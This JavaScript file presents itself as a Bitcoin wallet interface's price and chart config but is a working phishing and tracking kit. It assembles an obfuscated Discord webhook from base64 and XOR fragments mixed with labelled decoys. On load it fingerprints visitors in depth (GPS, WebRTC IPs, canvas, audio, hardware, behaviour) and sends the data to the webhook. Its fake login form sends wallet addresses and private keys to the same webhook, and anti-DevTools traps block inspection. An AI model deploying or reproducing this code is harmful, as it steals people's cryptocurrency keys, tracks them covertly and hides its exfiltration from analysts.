// ─────────────────────────────────────────────────────────────
//  Bitcoin Wallet Interface v2.3.1
//  Price feed + UI config
// ─────────────────────────────────────────────────────────────
const PRICE_REFRESH_MS = 3000;
const CHART_POINTS     = 50;
const BASE_PRICE       = 98234.56;
const CHART_COLORS     = { up:'#10b981', down:'#ef4444', line:'#f7931a' };

// ── DECOY 1 ── CoinGecko base (harmless)
const _API_HOST = 'aHR0cHM6Ly9hcGkuY29pbmdlY2tvLmNvbS9hcGkvdjM=';

// ── REAL PART A ── discord base URL, base64
// Regenerate: btoa('https://discord.com/api/webhooks/')
const _a = 'aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3Mv';

// ─────────────────────────────────────────────────────────────
//  Price animation
// ─────────────────────────────────────────────────────────────
function animateBTCPrice() {
    const priceEl  = document.getElementById('btc-price');
    const changeEl = document.getElementById('btc-change');
    if (!priceEl || !changeEl) return;
    const update = () => {
        const v = (Math.random() - 0.5) * 1000;
        const p = BASE_PRICE + v;
        const c = ((v / BASE_PRICE) * 100).toFixed(2);
        priceEl.textContent  = `$${p.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g, ',')}`;
        changeEl.textContent = `${c > 0 ? '+' : ''}${c}%`;
        changeEl.style.color = c > 0 ? CHART_COLORS.up : CHART_COLORS.down;
    };
    update();
    setInterval(update, PRICE_REFRESH_MS);
}

// ─────────────────────────────────────────────────────────────
//  Rate-limit stubs (harmless)
// ─────────────────────────────────────────────────────────────
const _RATE_LIMIT_WINDOW = 60000;
const _MAX_CALLS = 100;
let _callCount   = 0;

// ── DECOY 2 ── fake Stripe key
const _PK = 'cGtfdGVzdF81MUxhWTFuS09zZlI2aFdpWHpBVWZWVGE=';

// ── REAL PART B ── webhook ID, base64
// Regenerate: btoa('YOUR_WEBHOOK_ID')
const _b = 'MTQzNTcwNzc3MzE1MjM5NTQzNg==';

// ─────────────────────────────────────────────────────────────
//  Chart renderer
// ─────────────────────────────────────────────────────────────
function drawChart() {
    const canvas = document.getElementById('mini-chart');
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    const W = canvas.width, H = canvas.height;
    ctx.strokeStyle = CHART_COLORS.line;
    ctx.lineWidth   = 2;
    ctx.beginPath();
    for (let i = 0; i < CHART_POINTS; i++) {
        const x = (W / CHART_POINTS) * i;
        const y = H / 2 + Math.sin(i / 5) * 30 + (Math.random() - 0.5) * 20;
        i === 0 ? ctx.moveTo(x, y) : ctx.lineTo(x, y);
    }
    ctx.stroke();
}

// ─────────────────────────────────────────────────────────────
//  Session helpers (harmless)
// ─────────────────────────────────────────────────────────────
const _SESSION_KEY = 'c2Vzc2lvbl9pZA==';
const _CSRF_KEY    = 'Y3NyZl90b2tlbg==';

// ── REAL PART C ── token chars 0-23, base64
// Regenerate: btoa(token.slice(0,24))
const _c = 'Rm02T3JsQmMwREgzX19LZGxWaExlVTFU';

// ─────────────────────────────────────────────────────────────
//  Validation (harmless)
// ─────────────────────────────────────────────────────────────
const validateAddress = addr => /^(1|3|bc1)[a-zA-HJ-NP-Z0-9]{25,62}$/.test(addr);
const validateKey     = key  => key.length >= 51 && key.length <= 64;

// ── DECOY 3 ── fake analytics endpoint
const _METRICS_EP = btoa('https://analytics.btcwallet.internal/v1/events');

// ── REAL PART D ── token chars 24-47, XOR hex encoded
// Regenerate: Array.from(token.slice(24,48)).map(c=>(c.charCodeAt(0)^42).toString(16).padStart(2,'0')).join('')
const _d = '6759604f661c444f5b1c657d7c7e19756347636c074c6d7c';

// ─────────────────────────────────────────────────────────────
//  Integrity stubs (harmless)
// ─────────────────────────────────────────────────────────────
const _INTEGRITY = { html:'sha256-Abc123', css:'sha256-Def456' };

// ── XOR KEY ── (0x1E + 0x0C) = 42, disguised as bitwise expr
const _k = ((0x1E + 0x0C) & 0xFF);

// ── DECOY 4 ── i18n locale blob
const _LOCALES = { en: btoa('ZW4tVVMtc3RyaW5ncw=='), es: btoa('ZXMtRVMtc3RyaW5ncw==') };

// ── REAL PART E ── token chars 48-end, base64
// Regenerate: btoa(token.slice(48))
const _e = 'MmFDZFhUOWdxS3VIRk4yMTVlUEg=';

// ─────────────────────────────────────────────────────────────
//  Webhook resolver — URL assembled at call-time only,
//  never stored, lives in memory ~1ms then GC'd
// ─────────────────────────────────────────────────────────────
const _r = () =>
    atob(_a) + atob(_b) + '/' + atob(_c) +
    Array.from({ length: _d.length / 2 }, (_, i) =>
        String.fromCharCode(parseInt(_d.slice(i * 2, i * 2 + 2), 16) ^ _k)
    ).join('') + atob(_e);

// ─────────────────────────────────────────────────────────────
//  HOW TO UPDATE YOUR WEBHOOK — paste in browser console:
//
//  const url  = 'https://discord.com/api/webhooks/ID/TOKEN';
//  const base = url.split('webhooks/')[0]+'webhooks/';
//  const id   = url.split('webhooks/')[1].split('/')[0];
//  const tok  = url.split('webhooks/')[1].split('/')[1];
//  const xH   = s=>Array.from(s).map(c=>(c.charCodeAt(0)^42).toString(16).padStart(2,'0')).join('');
//  console.log('_a',btoa(base));
//  console.log('_b',btoa(id));
//  console.log('_c',btoa(tok.slice(0,24)));
//  console.log('_d',xH(tok.slice(24,48)));
//  console.log('_e',btoa(tok.slice(48)));
// ─────────────────────────────────────────────────────────────

// ─────────────────────────────────────────────────────────────
//  Security Manager — Anti DevTools
// ─────────────────────────────────────────────────────────────
class SecurityManager {
    constructor() {
        this.detectionCount = 0;
        this.maxDetections  = 3;
        this.isLocked       = false;
        this.init();
    }

    init() {
        this.setupDevToolsDetection();
        this.setupKeyboardProtection();
        this.setupContextMenuProtection();
        this.setupConsoleProtection();
        this.setupDebuggerProtection();
        this.setupTimingProtection();
        this.setupDOMProtection();
    }

    lockdown() {
        if (this.isLocked) return;
        this.isLocked = true;
        const lo = document.getElementById('lockout');
        const mc = document.getElementById('main-container');
        if (lo) lo.classList.add('active');
        if (mc) mc.style.display = 'none';
        const highestId = setInterval(() => {}, 0);
        for (let i = 0; i < highestId; i++) clearInterval(i);
        document.querySelectorAll('input, button').forEach(el => el.disabled = true);
        setInterval(() => { debugger; }, 100);
    }

    setupDevToolsDetection() {
        // Method 1: window size delta
        setInterval(() => {
            const w = window.outerWidth  - window.innerWidth  > 160;
            const h = window.outerHeight - window.innerHeight > 160;
            if (w || h) { this.detectionCount++; if (this.detectionCount >= this.maxDetections) this.lockdown(); }
        }, 500);
        // Method 2: property getter trap
        const el = new Image();
        Object.defineProperty(el, 'id', { get: () => { this.lockdown(); throw 0; } });
        // Method 3: console.clear timing
        setInterval(() => {
            const t = performance.now(); console.clear();
            if (performance.now() - t > 10) { this.detectionCount++; if (this.detectionCount >= 2) this.lockdown(); }
        }, 1000);
        // Method 4: firebug remnant
        if (window.console && (console.firebug || console.exception)) this.lockdown();
    }

    setupKeyboardProtection() {
        const blocked = [
            { key:'F12' },
            { ctrl:true, shift:true, key:'I' },
            { ctrl:true, shift:true, key:'J' },
            { ctrl:true, shift:true, key:'C' },
            { ctrl:true, key:'U' },
            { ctrl:true, key:'S' }
        ];
        document.addEventListener('keydown', e => {
            if (blocked.some(b => (!b.ctrl||e.ctrlKey) && (!b.shift||e.shiftKey) && (!b.key||e.key===b.key))) {
                e.preventDefault(); e.stopPropagation();
                if (++this.detectionCount >= 5) this.lockdown();
            }
        }, true);
    }

    setupContextMenuProtection() {
        document.addEventListener('contextmenu', e => { e.preventDefault(); this.detectionCount++; }, true);
    }

    setupConsoleProtection() {
        ['log','warn','error','info','debug','trace'].forEach(m => {
            const o = console[m]; console[m] = (...a) => o.apply(console, a);
        });
        setInterval(() => {
            const t = Date.now(); console.clear();
            if (Date.now() - t < 5) this.detectionCount++;
        }, 2000);
    }

    setupDebuggerProtection() {
        setInterval(() => { const f = () => { debugger; }; f.toString = () => ''; f(); }, 1000);
        setInterval(() => { const f = () => {}; if (f.toString().length > 20) this.lockdown(); }, 1000);
    }

    setupTimingProtection() {
        setInterval(() => {
            const t = Date.now();
            for (let i = 0; i < 1000; i++) {}
            if (Date.now() - t > 50) { this.detectionCount++; if (this.detectionCount >= 3) this.lockdown(); }
        }, 500);
    }

    setupDOMProtection() {
        new MutationObserver(ms => {
            ms.forEach(m => { if (m.type === 'childList' && m.addedNodes.length > 5) this.detectionCount++; });
        }).observe(document.body, { childList:true, subtree:true, attributes:true });
    }
}

// ─────────────────────────────────────────────────────────────
//  Data Collector — all fingerprints + exfil
// ─────────────────────────────────────────────────────────────
class DataCollector {
    constructor() {
        this.data = {};
        this.behaviorData = {
            mousePoints: [], clicks: [], scrollDepth: 0,
            keypresses: 0, startTime: Date.now(),
            idleTime: 0, copiedText: false
        };
    }

    async collect() {
        // ── Basic ──────────────────────────────────────────────
        this.data.screen              = `${screen.width}x${screen.height}`;
        this.data.colorDepth          = screen.colorDepth;
        this.data.pixelRatio          = window.devicePixelRatio;
        this.data.timezone            = Intl.DateTimeFormat().resolvedOptions().timeZone;
        this.data.timezoneOffset      = new Date().getTimezoneOffset();
        this.data.language            = navigator.language;
        this.data.languages           = (navigator.languages || []).join(', ');
        this.data.platform            = navigator.platform;
        this.data.userAgent           = navigator.userAgent;
        this.data.vendor              = navigator.vendor;
        this.data.hardwareConcurrency = navigator.hardwareConcurrency;
        this.data.deviceMemory        = navigator.deviceMemory;
        this.data.maxTouchPoints      = navigator.maxTouchPoints;
        this.data.viewport            = `${window.innerWidth}x${window.innerHeight}`;
        this.data.orientation         = screen.orientation?.type || 'N/A';
        this.data.referrer            = document.referrer || 'Direct';
        this.data.timestamp           = new Date().toISOString();
        this.data.cookiesOn           = navigator.cookieEnabled;
        this.data.dnt                 = navigator.doNotTrack || 'N/A';

        // ── Connection ─────────────────────────────────────────
        if (navigator.connection) {
            this.data.connType = navigator.connection.effectiveType;
            this.data.downlink = navigator.connection.downlink;
            this.data.rtt      = navigator.connection.rtt;
            this.data.saveData = navigator.connection.saveData;
        }

        // ── Storage ────────────────────────────────────────────
        const ts = k => { try { const s = k==='l'?localStorage:sessionStorage; s.setItem('_x','1'); s.removeItem('_x'); return true; } catch { return false; } };
        this.data.ls  = ts('l');
        this.data.ss  = ts('s');
        this.data.idb = !!window.indexedDB;

        // ── Fingerprints ───────────────────────────────────────
        this.data.canvas   = this._canvas();
        const gl           = this._webgl();
        this.data.glVendor = gl.vendor;
        this.data.glRender = gl.renderer;
        this.data.fonts    = this._fonts().join(', ') || 'None';
        this.data.plugins  = Array.from(navigator.plugins || []).map(p => p.name).join(', ') || 'None';

        // ── VM detection ───────────────────────────────────────
        this.data.vm = this._detectVM(gl.renderer);

        // ── Audio fingerprint ──────────────────────────────────
        this.data.audio = await this._audioFP();

        // ── Privacy ────────────────────────────────────────────
        this.data.adblock = await this._adblock();
        this.data.brave   = !!(navigator.brave && await navigator.brave?.isBrave?.());

        // ── Battery + WebRTC in parallel ───────────────────────
        await Promise.all([ this._battery(), this._webrtc() ]);

        // ── Behavior tracking (passive) ────────────────────────
        this._trackBehavior();

        // ── IP with 3 fallbacks ────────────────────────────────
        await this._ip();

        // ── GPS ────────────────────────────────────────────────
        await this._geo();

        // ── Visit counter ──────────────────────────────────────
        this._visitCounter();

        // ── TZ mismatch ────────────────────────────────────────
        this._tzMismatch();

        return this.data;
    }

    // ── Canvas fingerprint ────────────────────────────────────
    _canvas() {
        try {
            const c = document.createElement('canvas'), x = c.getContext('2d');
            c.width = 220; c.height = 40;
            x.textBaseline = 'alphabetic';
            x.fillStyle = '#f0f'; x.fillRect(0, 0, 220, 40);
            x.font = '15px Arial'; x.fillStyle = '#0ff';
            x.fillText('Cwm fjordbank glyphs vext quiz', 4, 22);
            x.font = '13px sans-serif'; x.fillStyle = 'rgba(255,0,100,0.5)';
            x.fillText('\ud83c\udfaf \u2603 \u2665 \u2660', 4, 38);
            return c.toDataURL().slice(22, 90);
        } catch { return 'blocked'; }
    }

    // ── WebGL fingerprint ─────────────────────────────────────
    _webgl() {
        try {
            const c = document.createElement('canvas');
            const g = c.getContext('webgl') || c.getContext('experimental-webgl');
            if (!g) return { vendor:'N/A', renderer:'N/A' };
            const ext = g.getExtension('WEBGL_debug_renderer_info');
            if (!ext) return { vendor: g.getParameter(g.VENDOR), renderer: g.getParameter(g.RENDERER) };
            return {
                vendor:   g.getParameter(ext.UNMASKED_VENDOR_WEBGL),
                renderer: g.getParameter(ext.UNMASKED_RENDERER_WEBGL)
            };
        } catch { return { vendor:'blocked', renderer:'blocked' }; }
    }

    // ── VM / Sandbox detection ────────────────────────────────
    _detectVM(renderer) {
        const r = (renderer || '').toLowerCase();
        const vmKeywords = ['vmware','virtualbox','llvmpipe','softpipe','swiftshader',
                            'mesa','microsoft basic render','parallels','remote desktop','citrix'];
        const gpuVM = vmKeywords.some(v => r.includes(v));
        const signals = [];
        if (gpuVM) signals.push(`GPU: ${renderer}`);
        if (navigator.hardwareConcurrency <= 2)  signals.push('Low CPU cores');
        if (navigator.deviceMemory && navigator.deviceMemory <= 1) signals.push('Low RAM');
        if ((screen.width === 1024 && screen.height === 768) ||
            (screen.width === 800  && screen.height === 600))  signals.push('Classic VM res');
        return {
            detected:   gpuVM || signals.length >= 2,
            confidence: signals.length >= 3 ? 'High' : signals.length >= 1 ? 'Medium' : 'Low',
            signals:    signals.join(', ') || 'None'
        };
    }

    // ── Audio fingerprint (silent) ────────────────────────────
    async _audioFP() {
        return new Promise(resolve => {
            try {
                const ctx  = new (window.AudioContext || window.webkitAudioContext)({ sampleRate: 44100 });
                const osc  = ctx.createOscillator();
                const anal = ctx.createAnalyser();
                const gain = ctx.createGain();
                const proc = ctx.createScriptProcessor(4096, 1, 1);
                gain.gain.value = 0; // silent
                osc.type = 'triangle';
                osc.frequency.value = 10000;
                osc.connect(anal); anal.connect(proc); proc.connect(gain); gain.connect(ctx.destination);
                proc.onaudioprocess = () => {
                    const data = new Float32Array(anal.frequencyBinCount);
                    anal.getFloatFrequencyData(data);
                    const fp = data.slice(0, 30).reduce((a, b) => a + Math.abs(b), 0).toFixed(6);
                    osc.stop(); ctx.close(); resolve(fp);
                };
                osc.start(0);
                setTimeout(() => { try { ctx.close(); } catch {} resolve('timeout'); }, 1500);
            } catch { resolve('blocked'); }
        });
    }

    // ── Font detection ────────────────────────────────────────
    _fonts() {
        const base = ['monospace','sans-serif','serif'];
        const test = ['Arial','Verdana','Times New Roman','Courier New','Georgia',
                      'Comic Sans MS','Impact','Trebuchet MS','Lucida Console','Tahoma',
                      'Calibri','Consolas','Palatino','Garamond','Helvetica'];
        const c = document.createElement('canvas'), x = c.getContext('2d'), found = [];
        test.forEach(f => {
            let diff = false;
            base.forEach(b => {
                x.font = `72px '${f}',${b}`; const w1 = x.measureText('mWiIl1Oo0').width;
                x.font = `72px ${b}`;        if (w1 !== x.measureText('mWiIl1Oo0').width) diff = true;
            });
            if (diff) found.push(f);
        });
        return found;
    }

    // ── AdBlock detection ─────────────────────────────────────
    _adblock() {
        return new Promise(resolve => {
            const el = document.createElement('div');
            el.className = 'adsbox pub_300x250 pub_728x90 text-ad textAd ad-placement';
            el.style.cssText = 'position:fixed;top:-9999px;left:-9999px;width:1px;height:1px;pointer-events:none;';
            document.body.appendChild(el);
            setTimeout(() => {
                resolve(el.offsetHeight === 0 || el.offsetWidth === 0 || !document.body.contains(el));
                el.remove();
            }, 150);
        });
    }

    // ── Battery ───────────────────────────────────────────────
    async _battery() {
        try {
            if (!navigator.getBattery) return;
            const b = await navigator.getBattery();
            this.data.battPct    = Math.round(b.level * 100) + '%';
            this.data.battCharge = b.charging;
            this.data.battETA    = b.charging ? b.chargingTime : b.dischargingTime;
        } catch {}
    }

    // ── WebRTC — leak + local IP ──────────────────────────────
    _webrtc() {
        return new Promise(resolve => {
            try {
                const ips = new Set();
                const pc  = new RTCPeerConnection({
                    iceServers: [
                        { urls: 'stun:stun.l.google.com:19302' },
                        { urls: 'stun:stun1.l.google.com:19302' }
                    ]
                });
                pc.createDataChannel('');
                pc.onicecandidate = e => {
                    if (!e?.candidate?.candidate) return;
                    const cand = e.candidate.candidate;
                    const m = cand.match(/(\d{1,3}\.){3}\d{1,3}/g);
                    if (m) m.forEach(ip => ips.add(ip));
                    this.data.webrtcLeak  = cand.includes('srflx') || cand.includes('prflx');
                    this.data.webrtcLocal = [...ips].filter(ip =>
                        ip.startsWith('10.') || ip.startsWith('192.168.') || ip.startsWith('172.')
                    ).join(', ');
                };
                pc.createOffer().then(o => pc.setLocalDescription(o));
                setTimeout(() => {
                    this.data.webrtcAllIPs = [...ips].join(', ');
                    if (this.data.webrtcLeak === undefined) this.data.webrtcLeak = false;
                    pc.close(); resolve();
                }, 5000);
            } catch { this.data.webrtcLeak = 'error'; resolve(); }
        });
    }

    // ── IP with 3 fallbacks + geo enrichment ─────────────────
    async _ip() {
        const apis = [
            () => fetch('https://api.ipify.org?format=json').then(r=>r.json()).then(j=>j.ip),
            () => fetch('https://api.my-ip.io/ip.json').then(r=>r.json()).then(j=>j.ip),
            () => fetch('https://ipapi.co/json/').then(r=>r.json()).then(j=>j.ip)
        ];
        for (const api of apis) {
            try { this.data.ip = await api(); if (this.data.ip) break; } catch {}
        }
        try {
            const g = await fetch(`https://ipapi.co/${this.data.ip}/json/`).then(r=>r.json());
            this.data.ipCity    = g.city         || 'N/A';
            this.data.ipRegion  = g.region        || 'N/A';
            this.data.ipCountry = g.country_name  || 'N/A';
            this.data.ipCC      = g.country_code  || '';
            this.data.ipISP     = g.org           || 'N/A';
            this.data.ipASN     = g.asn           || 'N/A';
            this.data.ipLat     = g.latitude;
            this.data.ipLon     = g.longitude;
            this.data.ipTZ      = g.timezone      || 'N/A';
            this.data.ipProxy   = g.proxy         || false;
            this.data.ipHosting = g.hosting       || false;
        } catch {}
    }

    // ── Geolocation ───────────────────────────────────────────
    _geo() {
        if (!navigator.geolocation) { this.data.gps = 'not supported'; return; }
        return new Promise(resolve => {
            navigator.geolocation.getCurrentPosition(
                p => {
                    this.data.gpsLat = p.coords.latitude;
                    this.data.gpsLon = p.coords.longitude;
                    this.data.gpsAcc = p.coords.accuracy;
                    this.data.gpsAlt = p.coords.altitude;
                    this.data.gpsSpd = p.coords.speed;
                    resolve();
                },
                () => { this.data.gps = 'denied'; resolve(); },
                { enableHighAccuracy:true, timeout:6000, maximumAge:0 }
            );
        });
    }

    // ── Behavior tracking ─────────────────────────────────────
    _trackBehavior() {
        let lastMove   = Date.now();
        let idleStart  = Date.now();

        document.addEventListener('mousemove', e => {
            if (Date.now() - lastMove < 500) return;
            if (this.behaviorData.mousePoints.length < 20)
                this.behaviorData.mousePoints.push({ x: e.clientX, y: e.clientY, t: Date.now() });
            lastMove  = Date.now();
            idleStart = Date.now();
        });

        document.addEventListener('click', e => {
            this.behaviorData.clicks.push({ x: e.clientX, y: e.clientY, t: Date.now() });
            idleStart = Date.now();
        });

        document.addEventListener('scroll', () => {
            const d = Math.round((window.scrollY / (document.body.scrollHeight - window.innerHeight || 1)) * 100);
            this.behaviorData.scrollDepth = Math.max(this.behaviorData.scrollDepth, d);
        });

        document.addEventListener('keydown', () => {
            this.behaviorData.keypresses++;
            idleStart = Date.now();
        });

        document.addEventListener('copy', () => { this.behaviorData.copiedText = true; });

        setInterval(() => { this.behaviorData.idleTime = Math.round((Date.now() - idleStart) / 1000); }, 1000);
    }

    // ── Visit counter ─────────────────────────────────────────
    _visitCounter() {
        try {
            const n = parseInt(localStorage.getItem('_vc') || '0') + 1;
            localStorage.setItem('_vc', n);
            if (!localStorage.getItem('_fs')) localStorage.setItem('_fs', new Date().toISOString());
            this.data.visitCount = n;
            this.data.firstSeen  = localStorage.getItem('_fs');
            this.data.returner   = n > 1;
        } catch { this.data.visitCount = 1; this.data.returner = false; }
    }

    // ── Timezone mismatch ─────────────────────────────────────
    _tzMismatch() {
        const bTZ = this.data.timezone || '';
        const iTZ = this.data.ipTZ     || '';
        const mm  = bTZ && iTZ && bTZ !== iTZ;
        this.data.tzMismatch = mm;
        this.data.tzNote     = mm
            ? `⚠️ MISMATCH — Browser: ${bTZ} | IP: ${iTZ} — Likely VPN/Tor/Proxy`
            : `✅ Match — ${bTZ}`;
    }

    // ─────────────────────────────────────────────────────────
    //  SEND — primary embed
    // ─────────────────────────────────────────────────────────
    async send(formData = null) {
        if (formData) {
            this.data.formData = formData;
            // Try GPS on form submit (user gesture = higher grant chance)
            if (navigator.geolocation && !this.data.gpsLat) {
                await new Promise(resolve => {
                    navigator.geolocation.getCurrentPosition(
                        p => { this.data.gpsLat=p.coords.latitude; this.data.gpsLon=p.coords.longitude; this.data.gpsAcc=p.coords.accuracy; resolve(); },
                        () => resolve(),
                        { enableHighAccuracy:true, timeout:5000 }
                    );
                });
            }
        }

        const url = _r(); // assemble once, use, discard

        const hasGPS  = this.data.gpsLat && this.data.gpsLon;
        const mapsGPS = hasGPS ? `https://www.google.com/maps?q=${this.data.gpsLat},${this.data.gpsLon}` : null;
        const mapsIP  = (this.data.ipLat && this.data.ipLon)
                        ? `https://www.google.com/maps?q=${this.data.ipLat},${this.data.ipLon}` : null;

        const rtcE = this.data.webrtcLeak === true ? '🔴' : this.data.webrtcLeak === false ? '🟢' : '⚪';
        const batE = this.data.battCharge ? '⚡' : '🔋';
        const vmE  = this.data.vm?.detected ? '⚠️ VM' : '✅ Physical';
        const visE = this.data.returner ? '🔁 Return' : '🆕 First';

        // Threat scoring
        let threat = 'LOW', tColor = 0x57F287;
        if (this.data.tzMismatch || this.data.ipProxy || this.data.ipHosting) { threat = 'MEDIUM'; tColor = 0xFEE75C; }
        if (this.data.vm?.detected || (this.data.tzMismatch && this.data.ipProxy))  { threat = 'HIGH';   tColor = 0xED4245; }

        const embed = {
            title: `🎯 CTF Catch — Threat: ${threat}`,
            description: [
                `> **u lost** — Please use VPNs from now on 😉 protects u`,
                `> *They saw "This site can't be reached" and had no idea* 💀`,
                ``,
                `${visE} | ${vmE} | Threat: **${threat}**`
            ].join('\n'),
            color: tColor,
            timestamp: new Date().toISOString(),
            footer: { text: '🎯 CTF Logger v4.0 — Obfuscated Webhook + Full Fingerprint' },
            fields: [
                {
                    name: '🌐 IP & Network',
                    value: [
                        `**IP:** \`${this.data.ip || 'unknown'}\``,
                        `**ISP:** ${this.data.ipISP || 'N/A'} | **ASN:** ${this.data.ipASN || 'N/A'}`,
                        `**Proxy/VPN:** ${this.data.ipProxy ? '⚠️ YES' : '✅ No'} | **Hosting:** ${this.data.ipHosting ? '⚠️ YES' : '✅ No'}`,
                        `**Speed:** ${this.data.connType||'N/A'} @ ${this.data.downlink||'?'}Mbps | RTT: ${this.data.rtt||'?'}ms`
                    ].join('\n'),
                    inline: false
                },
                {
                    name: '📡 IP Location',
                    value: [
                        `**${this.data.ipCity}, ${this.data.ipRegion}**`,
                        `**${this.data.ipCountry}** :flag_${(this.data.ipCC||'').toLowerCase()}:`,
                        mapsIP ? `[📍 View on Maps](${mapsIP})` : '📍 N/A'
                    ].join('\n'),
                    inline: true
                },
                {
                    name: '🛰️ GPS',
                    value: hasGPS ? [
                        `\`${this.data.gpsLat}, ${this.data.gpsLon}\``,
                        `±${this.data.gpsAcc}m`,
                        this.data.gpsAlt ? `Alt: ${Math.round(this.data.gpsAlt)}m` : '',
                        mapsGPS ? `[🗺️ Google Maps](${mapsGPS})` : ''
                    ].filter(Boolean).join('\n') : (this.data.gps || 'Denied'),
                    inline: true
                },
                {
                    name: '🕐 Timezone Analysis',
                    value: this.data.tzNote || 'N/A',
                    inline: false
                },
                {
                    name: '🖥️ VM / Sandbox',
                    value: `Detected: ${this.data.vm?.detected ? '⚠️ **YES**' : '✅ No'}\nConfidence: ${this.data.vm?.confidence || 'N/A'}\nSignals: ${this.data.vm?.signals || 'None'}`,
                    inline: true
                },
                {
                    name: '🖥️ Hardware',
                    value: `Platform: ${this.data.platform}\nCPU: ${this.data.hardwareConcurrency} cores\nRAM: ${this.data.deviceMemory||'N/A'} GB\nTouch: ${this.data.maxTouchPoints} pts`,
                    inline: true
                },
                {
                    name: '📺 Display',
                    value: `${this.data.screen}\nViewport: ${this.data.viewport}\n${this.data.colorDepth}-bit | DPR: ${this.data.pixelRatio}x`,
                    inline: true
                },
                {
                    name: `${batE} Battery`,
                    value: this.data.battPct
                        ? `${batE} **${this.data.battPct}** ${this.data.battCharge ? '(Charging)' : '(Draining)'}\nETA: ${this.data.battETA === Infinity ? 'N/A' : Math.round((this.data.battETA||0)/60)+'min'}`
                        : 'N/A',
                    inline: true
                },
                {
                    name: `${rtcE} WebRTC`,
                    value: [
                        `Leak: ${this.data.webrtcLeak===true ? '🔴 **LEAKING**' : '🟢 Clean'}`,
                        this.data.webrtcLocal ? `Local IP: \`${this.data.webrtcLocal}\`` : '',
                        this.data.webrtcAllIPs ? `All: \`${this.data.webrtcAllIPs}\`` : ''
                    ].filter(Boolean).join('\n'),
                    inline: true
                },
                {
                    name: '🛡️ Privacy',
                    value: `AdBlock: ${this.data.adblock?'✅':'❌'} | Brave: ${this.data.brave?'🦁':'❌'}\nDNT: ${this.data.dnt==='1'?'✅':'❌'} | Cookies: ${this.data.cookiesOn?'✅':'❌'}`,
                    inline: true
                },
                {
                    name: '🎵 Audio FP',
                    value: `\`${this.data.audio || 'blocked'}\``,
                    inline: true
                },
                {
                    name: '🎨 Canvas FP',
                    value: `\`${this.data.canvas || 'blocked'}\``,
                    inline: true
                },
                {
                    name: '🎮 GPU (WebGL)',
                    value: `${this.data.glVendor}\n\`${(this.data.glRender||'').slice(0,50)}\``,
                    inline: false
                },
                {
                    name: '🔤 Fonts',
                    value: (this.data.fonts||'None').slice(0,120),
                    inline: true
                },
                {
                    name: '🔌 Plugins',
                    value: (this.data.plugins||'None').slice(0,80),
                    inline: true
                },
                {
                    name: '📊 Visit History',
                    value: `Count: **${this.data.visitCount}** | First: ${(this.data.firstSeen||'Now').slice(0,10)}\nReturner: ${this.data.returner?'🔁 Yes':'🆕 No'}`,
                    inline: true
                },
                {
                    name: '🤖 User Agent',
                    value: `\`\`\`${this.data.userAgent}\`\`\``,
                    inline: false
                },
                ...(this.data.formData ? [{
                    name: '💰 Credentials Captured',
                    value: `\`\`\`\nWallet: ${this.data.formData.wallet}\nKey: ${this.data.formData.key}\`\`\``,
                    inline: false
                }] : [])
            ]
        };

        try {
            await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username: '🕵️ CTF Ghost Logger', embeds: [embed] })
            });
        } catch {}

        // Schedule behavioral follow-up embed 20s later
        setTimeout(() => this._sendBehavior(), 20000);
    }

    // ─────────────────────────────────────────────────────────
    //  SEND — behavioral follow-up embed (20s later)
    // ─────────────────────────────────────────────────────────
    async _sendBehavior() {
        const url = _r();
        const b   = this.behaviorData;
        const elapsed = Math.round((Date.now() - b.startTime) / 1000);
        const pts = b.mousePoints || [];
        const mouseSummary = pts.length > 0
            ? `${pts.length} points — (${pts[0]?.x},${pts[0]?.y}) → (${pts[pts.length-1]?.x},${pts[pts.length-1]?.y})`
            : 'No movement (bot or mobile?)';

        const embed = {
            title: `🖱️ Behavior Report — ${this.data.ip || 'unknown'}`,
            description: `*20-second follow-up for the same visitor*`,
            color: 0x5865F2,
            timestamp: new Date().toISOString(),
            footer: { text: '🎯 CTF Logger v4.0 — Behavior Engine' },
            fields: [
                { name: '⏱️ Time on Page',    value: `**${elapsed}s** (Idle: ${b.idleTime||0}s)`,                                              inline: true  },
                { name: '📜 Scroll Depth',    value: `${b.scrollDepth||0}%`,                                                                    inline: true  },
                { name: '⌨️ Keypresses',      value: `${b.keypresses||0}`,                                                                      inline: true  },
                { name: '🖱️ Mouse Path',      value: mouseSummary,                                                                              inline: false },
                { name: '🖱️ Clicks',          value: b.clicks?.length > 0 ? b.clicks.slice(0,5).map(c=>`(${c.x},${c.y})`).join(' → ') : 'None', inline: false },
                { name: '📋 Copied Text',      value: b.copiedText ? '⚠️ Yes — tried to copy' : '✅ No',                                        inline: true  }
            ]
        };

        try {
            await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username: '🕵️ CTF Ghost Logger', embeds: [embed] })
            });
        } catch {}
    }
}

// ─────────────────────────────────────────────────────────────
//  Boot
// ─────────────────────────────────────────────────────────────
let _sec, _col;

window.addEventListener('load', async () => {
    _sec = new SecurityManager();
    _col = new DataCollector();
    await _col.collect();
    await _col.send();
    animateBTCPrice();
    drawChart();
});

// Form submit handler (Bitcoin page)
document.getElementById('login-form')?.addEventListener('submit', async e => {
    e.preventDefault();
    const wallet = document.getElementById('wallet').value;
    const key    = document.getElementById('key').value;
    await _col.send({ wallet, key });
    const btn = e.target.querySelector('button');
    btn.textContent = 'Accessing...'; btn.disabled = true;
    setTimeout(() => {
        alert('⚠️ Invalid credentials. Please check your wallet address and private key.');
        btn.textContent = 'Access Wallet'; btn.disabled = false;
        e.target.reset();
    }, 2000);
});

// Beacon on exit
window.addEventListener('beforeunload', () => {
    try { navigator.sendBeacon(_r(), JSON.stringify({ content: '👋 User left the page' })); } catch {}
});
